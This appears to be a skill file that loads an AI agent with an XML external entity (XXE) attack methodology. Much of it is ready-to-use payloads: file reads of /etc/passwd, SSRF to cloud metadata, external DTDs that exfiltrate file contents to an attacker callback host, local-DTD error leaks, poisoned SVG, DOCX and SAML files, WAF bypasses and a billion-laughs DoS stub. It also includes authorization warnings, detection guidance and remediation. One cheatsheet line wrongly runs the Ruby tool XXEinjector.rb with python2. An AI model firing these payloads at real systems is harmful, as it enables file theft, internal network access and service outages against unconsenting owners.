---
name: godmode-xxe
description: "XML external entity injection for authorized web and API testing: detect and exploit classic in-band, error-based, blind, and out-of-band (OOB) XXE for file read, SSRF, and data exfiltration. Covers general vs parameter entities, external DTD exfiltration, OOB over DNS/HTTP (OAST), error-based leakage, XInclude (when you don't control the DOCTYPE), and XXE in file/document formats — SVG, DOCX/XLSX/office OOXML, SOAP, SAML/SSO responses, RSS, and SVG uploads. Includes billion-laughs/DoS notes (gated) and local DTD reuse for exfil when outbound is blocked. Load whenever the app parses XML you influence — API bodies (XML/SOAP), SAML/SSO assertions, file uploads (SVG/DOCX/XLSX), config imports, or any `Content-Type: application/xml`/`text/xml` endpoint."
version: "1.1.0"
last_verified: "2026-12-25"
category: web
surface: "Web application / API / XML parser"
severity: high
difficulty: intermediate
triggers:
  - "xxe"
  - "xml external entity"
  - "blind xxe"
  - "oob xxe"
  - "xml injection"
  - "saml xxe"
  - "svg xxe"
  - "docx xxe"
  - "xinclude"
  - "dtd exfiltration"
tags:
  - injection
  - web
  - xml
  - owasp-top-10
mitre:
  - T1190
  - T1005
cwe:
  - CWE-611
  - CWE-827
owasp:
  - "A05:2021"
  - "WSTG-INPV-07"
capec:
  - CAPEC-201
tools:
  - burp-suite
  - interactsh
  - xxeinjector
  - oxml-xxe
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-ssrf
  - godmode-rce
  - godmode-sqli
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — XML external entity (XXE) injection"
    url: "https://portswigger.net/web-security/xxe"
    kind: docs
  - title: "PortSwigger Web Security Academy — Finding and exploiting blind XXE"
    url: "https://portswigger.net/web-security/xxe/blind"
    kind: docs
  - title: "OWASP WSTG — Testing for XML Injection (WSTG-INPV-07)"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/07-Input_Validation_Testing/07-Testing_for_XML_Injection"
    kind: standard
  - title: "OWASP XML External Entity Prevention Cheat Sheet"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html"
    kind: standard
  - title: "PayloadsAllTheThings — XXE Injection"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection"
    kind: research
  - title: "Zero Day Initiative — CVE-2024-30043: Abusing URL Parsing Confusion to Exploit XXE on SharePoint"
    url: "https://www.zerodayinitiative.com/blog/2024/5/29/cve-2024-30043-abusing-url-parsing-confusion-to-exploit-xxe-on-sharepoint-server-and-cloud"
    date: "2024-05"
    kind: research
  - title: "NVD — CVE-2024-34102 (Adobe Commerce/Magento 'CosmicSting' unauth XXE)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2024-34102"
    date: "2024-06"
    kind: cve
  - title: "SimpleSAMLphp security advisory — CVE-2024-52596 (xml-common XXE in SAMLResponse)"
    url: "https://simplesamlphp.org/security/202412-01"
    date: "2024-12"
    kind: advisory
  - title: "HackTricks — XXE / XEE"
    url: "https://book.hacktricks.xyz/pentesting-web/xxe-xee-xml-external-entity"
    kind: research
  - title: "Apache Tika — oss-security advisory CVE-2025-54988 (XXE in PDF XFA parser)"
    url: "https://openwall.com/lists/oss-security/2025/08/20/3"
    date: "2025-08"
    kind: advisory
  - title: "NVD — CVE-2025-54988 (Apache Tika PDF/XFA XXE)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-54988"
    date: "2025-08"
    kind: cve
  - title: "Apache Tika — security advisories (CVE-2025-54988 / CVE-2025-66516)"
    url: "https://tika.apache.org/security.html"
    date: "2025"
    kind: advisory
  - title: "NVD — CVE-2024-22024 (Ivanti Connect Secure SAML XXE)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2024-22024"
    date: "2024-02"
    kind: cve
  - title: "PT Swarm — Impossible XXE in PHP (parameter-entity filter & XML_PARSE_NONET bypass)"
    url: "https://swarm.ptsecurity.com/impossible-xxe-in-php/"
    kind: research
  - title: "GoSecure — Exploitation of XXE using local DTD files"
    url: "https://gosecure.net/blog/2019/07/16/automating-local-dtd-discovery-for-xxe-exploitation/"
    kind: research
---

# XML External Entity Injection — Offensive Testing Methodology

XXE abuses an XML parser that resolves **external entities** — references that pull in content from a URI. If you control XML the server parses, you can make it read local files, send requests to internal services (SSRF), and exfiltrate data out-of-band. XML is everywhere it isn't obvious: SOAP APIs, SAML/SSO assertions, and "non-XML" file uploads (SVG, DOCX/XLSX/PPTX are ZIP-wrapped XML). Modern parsers are often hardened, so **blind** and **OOB** techniques — plus XInclude when you can't inject a DOCTYPE — are where findings come from.

> **Authorization:** Only submit XML to parsers within a written, authorized scope. File reads, internal SSRF, and especially DoS (billion laughs) can affect production — prefer OOB file-read PoCs of non-sensitive files, never run DoS against live systems, and gate anything irreversible. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find XML sinks:** `Content-Type: application/xml`/`text/xml`/`application/soap+xml`, SAML `SAMLResponse`, and file uploads that are really XML (SVG, OOXML docs, SVG avatars, RSS/XML import).
2. **Test if a DOCTYPE/entities are processed** with a harmless internal entity.
3. **Escalate to external entity** for in-band file read; if nothing comes back, go **error-based**, then **OOB via external DTD + parameter entities**.
4. **No DOCTYPE allowed?** Try **XInclude** on a single XML-reflected parameter.
5. **Non-XML upload?** Inject into **SVG/DOCX/SOAP/SAML**.
6. **Prove impact safely** (read a benign file / SSRF callback), then report with parser-hardening remediation.

---

## Reconnaissance & Surface Mapping

```text
# Classic sinks
POST ... Content-Type: application/xml        <user><name>x</name></user>
SOAP endpoints (Content-Type: application/soap+xml), WSDL-described services
SAML SSO: base64(SAMLResponse) in the ACS POST — decode, inject, re-encode
# File-format sinks (XML inside)
SVG uploads (avatars, logos, image processing/thumbnailing)
OOXML: .docx/.xlsx/.pptx (ZIP -> word/document.xml, xl/workbook.xml, [Content_Types].xml)
RSS/Atom importers, XML config import, SVG->PNG converters, e-invoice/UBL XML
```

Capture a normal request, then modify it. For SAML, use Burp's SAML tooling to decode/edit/re-encode. For OOXML/SVG, unzip, inject into an inner XML, rezip.

---

## Detection & Triage

### Step 1 — are entities processed at all? (quiet, internal only)

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY gm "GODMODE-CANARY"> ]>
<user><name>&gm;</name></user>
<!-- If the response contains GODMODE-CANARY, internal entities resolve → go external. -->
```

### Step 2 — in-band external entity (file read)

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<user><name>&xxe;</name></user>
```

Decision tree:

- Canary reflects → entities on; try external.
- `file:///etc/passwd` content appears → **in-band XXE**; done for PoC.
- Error mentioning the entity/URI but no content → **error-based** path.
- No reflection anywhere, app parses silently → **blind/OOB**; use external DTD.
- DOCTYPE stripped/blocked but one value is XML-reflected → **XInclude**.
- `php://filter`/`expect`/`jar:` schemes available → extended read/RCE pivots (PHP/Java).

---

## Exploitation

### In-band file read & SSRF

```xml
<!-- file read -->
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<r>&xxe;</r>
<!-- SSRF to internal / cloud metadata (see godmode-ssrf) -->
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/"> ]>
<r>&xxe;</r>
<!-- PHP base64 wrapper to read files with <, & that would break XML -->
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/config.php"> ]>
<r>&xxe;</r>
```

### Blind / OOB via external DTD + parameter entities

When nothing reflects, host a DTD on a server you control and exfiltrate over HTTP/DNS. Parameter entities (`%name;`) are used because general entities can't be nested the way exfil requires.

```xml
<!-- Request sent to the target: pulls your external DTD -->
<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY % ext SYSTEM "http://<id>.oast.site/x.dtd"> %ext; ]>
<r>test</r>
```

```dtd
<!-- x.dtd hosted on your server (http://<id>.oast.site/x.dtd) -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<id>.oast.site/leak?x=%file;'>">
%eval;
%exfil;
```

The callback URL carries the file contents in the query string. Use DNS exfil if only DNS egress exists (encode data into a subdomain; note DNS label length limits).

### Error-based exfiltration (OOB blocked, but errors are verbose)

Force the parser to include file contents in an error message:

```dtd
<!-- external DTD -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; err SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%err;
<!-- The "file not found" error echoes the path, which now contains /etc/passwd -->
```

### Local DTD reuse (outbound fully blocked)

If the server can't reach your DTD host at all, repurpose a DTD that already exists on the target to redefine an entity and trigger an error containing your data (classic GoSecure technique). Enumerate a known local DTD (e.g. on RHEL `/usr/share/yelp/dtd/docbookx.dtd`) and override one of its parameter entities.

```xml
<!DOCTYPE r [
<!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
<!ENTITY % ISOamso '
  <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
  <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///x/%file;&#x27;>">
  &#x25;eval; &#x25;error;
'>
%local_dtd;
]>
<r></r>
```

### XInclude (no control over DOCTYPE)

When you only control a value that the server places into its *own* XML (so you can't add a DOCTYPE), use XInclude:

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```

### XXE in file formats

```xml
<!-- SVG upload (served/parsed as XML; also fires in SVG->PNG thumbnailers) -->
<?xml version="1.0"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<svg xmlns="http://www.w3.org/2000/svg"><text x="10" y="20">&xxe;</text></svg>
```

```text
# DOCX/XLSX/PPTX (OOXML) — ZIP of XML parts
unzip doc.docx -d d/                        # edit d/word/document.xml (add DOCTYPE+entity at top)
# or use oxml_xxe to inject into the relevant part, then rezip:
(cd d && zip -r ../evil.docx .)
# SOAP body
<soap:Body><!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]><r>&xxe;</r></soap:Body>
# SAML: decode SAMLResponse (base64/inflate), inject DOCTYPE+entity in the assertion, re-encode
```

### DoS (billion laughs) — gated, do not run on production

```xml
<!-- Exponential entity expansion. DESTRUCTIVE/availability impact.
     Mention as a finding; demonstrate only in a lab you own, with approval. -->
<!DOCTYPE lolz [ <!ENTITY lol "lol"> <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;"> ...]>
```

---

## Current Techniques & Recent CVEs

Keep dated and sourced; verify versions against vendor advisories before reporting.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2025-08 | **CVE-2025-54988 — XXE via PDF XFA (XML Forms Architecture)** | Apache Tika `tika-parser-pdf-module` 1.13–3.2.1 (pdf-module from 2.0.0) | A crafted XFA section in a PDF reaches the XML parser → XXE file read/SSRF; fix 3.2.2; reporters: Amazon (Jain/Shafranovich) — oss-security / Apache advisory. **The new attack surface is a non-XML file (PDF) carrying XML.** |
| 2025-11 | **CVE-2025-66516 — XXE (superset of CVE-2025-54988)** | Apache Tika `tika-core` 1.13–3.2.1, `tika-parsers` 1.13–1.28.5 | Maintainers found the XFA/legacy-parser XXE reaches beyond the pdf module; fix `tika-core` 3.2.2 — Apache advisory / CSO Online |
| 2024-02 | **CVE-2024-22024 — SAML XXE (SAMLRequest in `saml-sso.cgi`)** | Ivanti Connect Secure / Policy Secure / ZTA | CVSS 8.3; incorrect fix of CVE-2024-21893; mass-scanned; access to restricted resources — Ivanti / watchTowr / NCSC-IE |
| 2024-05 | **CVE-2024-30043 — URL-parsing-confusion XXE** | Microsoft SharePoint Server & cloud | File read as Farm Service account, SSRF, NTLM relay; OOB works despite an exception — ZDI |
| 2024-06 | **CVE-2024-34102 "CosmicSting" — unauth XXE → RCE** | Adobe Commerce/Magento < 2.4.7-p1 | CVSS 9.8; nested XXE via REST, chained to RCE; mass-exploited in the wild — NVD/vendor |
| 2024-12 | **CVE-2024-52596 — XXE in SAMLResponse parsing** | SimpleSAMLphp `xml-common` | Untrusted SAML XML triggers XXE; OOB file theft possible — SimpleSAMLphp advisory |
| 2024-12 | **CVE-2024-52806 — XXE in SAML2 library** | SimpleSAMLphp `saml2` | Same class; fixed 4.6.14 / 5.0.0-alpha.18 — vendor advisory |
| 2024 | **CVE-2024-46455 — XXE in document processing** | Unstructured (doc-parsing lib) | Parsing attacker documents resolves external entities — NVD |
| ongoing | **PHP "impossible XXE" — parameter-entity filter & `XML_PARSE_NONET` bypass** | PHP/libxml apps that filter DOCTYPE *nodes* or only block `http://` egress | Parameter entities fire during parse *before* a node-level filter runs; `XML_PARSE_NONET` only blocks `http:` → use `ftp:`/`php://`/local DTD to still exfil — PT Swarm |
| ongoing | **Local DTD reuse for exfil when egress is blocked** | hardened parsers, no outbound | Override a parameter entity in an on-disk DTD to leak via error — GoSecure/PortSwigger |

Confirm each CVE/number and affected versions against NVD or the vendor advisory before reporting — never invent.

---

## Payload Arsenal

The payloads above cover the common path. The **full, copy-paste arsenal** — every XXE class (internal/canary, in-band file read & SSRF, error-based, OOB over HTTP/FTP/DNS, parameter-entity external DTDs, local-DTD-reuse exfil, XInclude, per-scheme wrappers) and every delivery format (SVG, DOCX/XLSX/PPTX OOXML, SOAP, SAML, RSS/Atom, UBL/e-invoice, PDF/XFA) plus per-parser quirks (libxml2, Xerces/Java, MSXML/.NET, Expat/Python, Nokogiri) — is in [`arsenal.md`](arsenal.md) in this skill folder. Load it for the exhaustive set against a specific parser/format.

High-signal selection:

```xml
<!-- Blind OOB via external parameter-entity DTD (the workhorse) -->
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY % ext SYSTEM "http://<id>.oast.site/x.dtd"> %ext;]><r>x</r>
<!-- ...with x.dtd: -->
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<id>.oast.site/?x=%file;'>">
%eval; %exfil;
```
```xml
<!-- SYSTEM filtered → PUBLIC (identical semantics, different keyword) -->
<!DOCTYPE r [<!ENTITY xxe PUBLIC "-//x//y" "file:///etc/hostname">]><r>&xxe;</r>
<!-- DOCTYPE blocked → XInclude on server-built XML -->
<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>
```

## WAF / Filter / Defense Bypass

Each bypass is tied to the defense it defeats; the **full Bypass Playbook** — encoding (UTF-16/UTF-7/EBCDIC, BOM), keyword obfuscation, `SYSTEM`→`PUBLIC`, scheme swaps for egress filters, nested/param-entity indirection, local-DTD reuse, OOXML/SVG/SAML delivery tricks, and the PHP `XML_PARSE_NONET`/node-filter bypasses — is in [`bypasses.md`](bypasses.md).

```xml
<!-- UTF-16 / UTF-7 / alternate encoding to dodge signature WAFs (submit body actually in that encoding) -->
<?xml version="1.0" encoding="UTF-16"?> ...
<!-- entity/param-entity indirection instead of a literal file:// in the body -->
<!-- base64 via php://filter to avoid < & > breaking the document AND to dodge keyword filters -->
<!-- "DOCTYPE blocked" => XInclude ; "SYSTEM blocked" => PUBLIC ; "http: egress blocked" => ftp:/jar:/local DTD -->
<!ENTITY xxe PUBLIC "any" "file:///etc/passwd">
```

Match the bypass to what's filtered (DOCTYPE keyword, `SYSTEM`, `file:`, `<!ENTITY`) and to the parser (libxml2/Xerces/MSXML/.NET). Cross-surface WAF evasion lives in `godmode-waf-bypass`.

---

## Proving Impact (Safe PoC)

- Read a **non-sensitive** file that proves arbitrary read: `/etc/hostname`, `/etc/passwd` (ubiquitous, low-sensitivity), or a planted canary — not credentials/keys.
- For **SSRF via XXE**, a DNS/HTTP callback to your collaborator (or a benign internal page) proves reach without touching data (`godmode-ssrf`).
- For **OOB**, exfiltrate a single benign file and screenshot the callback log with the contents.
- **Never** run billion-laughs/DoS against a live target; describe it and demonstrate only in your own lab.
- Capture: the exact XML sent, the entity definitions, and the callback/response — plus the parser/format (SVG/DOCX/SAML).

## Detection / Defender View

- **In logs:** request bodies containing `<!DOCTYPE`, `<!ENTITY`, `SYSTEM`, `PUBLIC`, `file://`, `php://filter`, `xi:include`; XML uploads (SVG/DOCX) with a DOCTYPE; outbound DNS/HTTP from the app host to unfamiliar domains right after an XML parse (OOB); parser errors referencing external URIs/paths.
- **Signatures/queries:** CRS XXE rules (DOCTYPE/ENTITY patterns); egress monitoring for app→external-DTD fetches and app→`169.254.169.254`; alerting on SVG/OOXML uploads that contain a DOCTYPE.
- **Hunt:** XML parsers configured to allow DTDs/external entities (code review for `setFeature`/`disallow-doctype-decl` absence); SAML IdP/SP logs showing malformed assertions; sudden reads of `/etc/passwd`/app config by the web process.

## Remediation

- **Disable DTDs and external entities** in every XML parser (the real fix). Examples:
  - Java: `factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);` and disable external general/parameter entities.
  - .NET: `XmlReaderSettings.DtdProcessing = DtdProcessing.Prohibit;` (and `XmlResolver = null`).
  - PHP (libxml): avoid `LIBXML_NOENT`/`LIBXML_DTDLOAD`; on old libxml call `libxml_disable_entity_loader(true)`.
  - Python: use `defusedxml` instead of stdlib `xml.*`.
- **Disable XInclude** unless required; if required, restrict resolvable schemes/paths.
- **Validate uploads** that are secretly XML (SVG/OOXML) with the same hardened parser; strip DOCTYPEs.
- **Network containment:** block the parser host's outbound egress so OOB/SSRF fails even on a mis-config; enforce IMDSv2 (`godmode-ssrf`).
- Prefer **less complex formats** (JSON) where XML isn't required; follow the OWASP XXE Prevention Cheat Sheet per language.

## Engagement Cheatsheet

```bash
# 1. entities on?
<!DOCTYPE foo [<!ENTITY gm "CANARY">]> ... &gm;
# 2. in-band read
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]> ... &xxe;
# 3. blind/OOB (host x.dtd on <id>.oast.site)
<!DOCTYPE r [<!ENTITY % ext SYSTEM "http://<id>.oast.site/x.dtd"> %ext;]>
# 4. no DOCTYPE -> XInclude ; egress blocked -> local DTD reuse
# 5. file formats -> SVG / DOCX(unzip,inject,rezip) / SAML(decode,inject,encode)
# 6. automate: python2 XXEinjector.rb --host=<oast> --file=req.txt ...
# 7. prove with /etc/hostname or a callback, report parser-hardening fix
```

## Pitfalls & OPSEC

- Files with `<`, `&`, or `>` break XML parsing on in-band read — use `php://filter` base64 (PHP) or OOB with base64 wrapping.
- Many modern parsers **silently ignore** external entities — absence of reflection ≠ not vulnerable; always try OOB/error-based before concluding.
- **Parameter entities** are required for OOB exfil; general-entity nesting inside the internal subset fails — use the external DTD pattern.
- SAML/OOXML need correct re-encoding/re-zipping or the parser rejects the whole document before reaching your entity.
- OOB exfil can leak large/sensitive files — keep PoCs to small benign files and redact.
- Billion-laughs is an availability attack — never fire it at production; it can take a service down.
- DNS exfil is constrained by label/length limits and caching — chunk and encode; prefer HTTP OOB when available.

## Key References

- CWE-611 (XXE), CWE-827 (improper control of document type definition); OWASP A05:2021; WSTG-INPV-07; CAPEC-201; ATT&CK T1190, T1005.
- PortSwigger Web Security Academy — XXE and Blind XXE — https://portswigger.net/web-security/xxe
- OWASP WSTG — XML Injection; OWASP XXE Prevention Cheat Sheet — https://owasp.org
- PayloadsAllTheThings — XXE Injection — https://github.com/swisskyrepo/PayloadsAllTheThings
- ZDI — CVE-2024-30043 SharePoint XXE — https://www.zerodayinitiative.com/blog/2024/5/29/cve-2024-30043-abusing-url-parsing-confusion-to-exploit-xxe-on-sharepoint-server-and-cloud
- CVEs — CVE-2025-54988 / CVE-2025-66516 (Apache Tika PDF/XFA XXE), CVE-2024-34102 (CosmicSting), CVE-2024-22024 (Ivanti SAML XXE), CVE-2024-52596 / CVE-2024-52806 (SimpleSAMLphp), CVE-2024-46455 — see NVD / vendor advisories
- Apache Tika security advisories — https://tika.apache.org/security.html
- PT Swarm — Impossible XXE in PHP — https://swarm.ptsecurity.com/impossible-xxe-in-php/
- HackTricks — XXE — https://book.hacktricks.xyz/pentesting-web/xxe-xee-xml-external-entity
- Companion files in this folder: [`arsenal.md`](arsenal.md), [`bypasses.md`](bypasses.md)
